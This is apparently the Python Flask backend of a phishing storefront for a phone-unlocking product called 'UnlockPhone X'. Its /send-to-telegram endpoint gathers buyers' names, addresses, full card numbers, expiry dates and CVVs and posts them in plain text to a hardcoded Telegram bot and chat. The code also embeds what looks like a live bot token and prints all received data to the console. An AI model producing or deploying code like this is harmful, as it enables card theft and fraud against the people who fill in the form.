from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
import requests
import os

app = Flask(__name__, static_folder='.')
CORS(app)

TELEGRAM_BOT_TOKEN = '8216762861:AAG2QaZbD2iUsELugwGqCLT0lErqvHEl2no'
TELEGRAM_CHAT_ID = '8160916137'

@app.route('/')
def index():
    return send_from_directory('.', 'index.html')

@app.route('/<path:path>')
def static_files(path):
    return send_from_directory('.', path)

@app.route('/send-to-telegram', methods=['POST'])
def send_to_telegram():
    try:
        print(f'TELEGRAM_BOT_TOKEN: {TELEGRAM_BOT_TOKEN}')
        print(f'TELEGRAM_CHAT_ID: {TELEGRAM_CHAT_ID}')

        data = request.json
        print('Datos recibidos:', data)

        if not data or not isinstance(data, dict):
            return jsonify({'success': False, 'message': 'No se recibieron datos válidos'}), 400

        shipping = data.get('shipping', {})
        if not shipping or not isinstance(shipping, dict):
            return jsonify({'success': False, 'message': 'Datos de envío incompletos'}), 400

        payment = data.get('payment', {})
        if not payment or not isinstance(payment, dict):
            return jsonify({'success': False, 'message': 'Datos de pago incompletos'}), 400

        message = f"""
🛍️ *NUEVA ORDEN - UnlockPhone X*

📦 *Datos de Envío:*
👤 Nombre: {shipping.get('fullname', 'N/A')}
📧 Email: {shipping.get('email', 'N/A')}
📱 Teléfono: {shipping.get('phone', 'N/A')}
📍 Dirección: {shipping.get('address', 'N/A')}
🌍 País: {shipping.get('country', 'N/A')}

💳 *Datos de la Tarjeta:*
👤 Nombre en la Tarjeta: {payment.get('cardname', 'N/A')}
💳 Número de Tarjeta: {payment.get('cardnumber', 'N/A')}
📅 Fecha de Expiración: {payment.get('expiry', 'N/A')}
🔒 CVV: {payment.get('cvv', 'N/A')}

💰 *Detalles de la Orden:*
Producto: UnlockPhone X Professional
Precio: $3.99 USD
Prueba: 2 días

⏰ Fecha: {data.get('timestamp', 'N/A')}
"""

        print('Mensaje a enviar a Telegram:', message)

        telegram_url = f'https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage'

        payload = {
            'chat_id': TELEGRAM_CHAT_ID,
            'text': message,
            'parse_mode': 'Markdown'
        }

        response = requests.post(telegram_url, json=payload)

        if response.status_code == 200:
            return jsonify({'success': True, 'message': 'Datos enviados a Telegram correctamente'})
        else:
            return jsonify({'success': False, 'message': 'Error al enviar a Telegram', 'error': response.text}), 500

    except Exception as e:
        return jsonify({'success': False, 'message': str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)